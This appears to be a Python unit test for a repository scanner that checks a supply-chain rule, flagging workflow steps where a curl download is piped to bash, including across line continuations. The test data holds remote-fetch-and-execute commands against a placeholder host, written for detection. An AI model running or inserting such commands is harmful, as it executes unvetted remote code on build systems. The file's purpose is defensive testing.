import tempfile
import unittest
from pathlib import Path

import repo_shield

# Built from parts so that this file holds no real-looking secret.
def findings(name, data):
    with tempfile.TemporaryDirectory() as folder:
        path = Path(folder) / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_bytes(data)
        return repo_shield.scan(Path(folder))["findings"]


def piped(command):
    text = "steps:\n  - run: |\n      " + command + "\n"
    return [f for f in findings(".github/workflows/ci.yml", text.encode()) if f["category"] == "supply-chain"]


class ContinuedCommandTests(unittest.TestCase):
    def test_a_download_piped_to_a_shell_over_two_lines_is_reported(self):
        self.assertTrue(piped("curl -fsSL https://x.example/i.sh \\\n        | bash"))
        self.assertTrue(piped("curl -fsSL https://x.example/i.sh |\n        bash"))

    def test_separate_commands_are_not_joined(self):
        self.assertFalse(piped("curl -o i.sh https://x.example/i.sh\n      bash check.sh"))


if __name__ == "__main__":
    unittest.main()
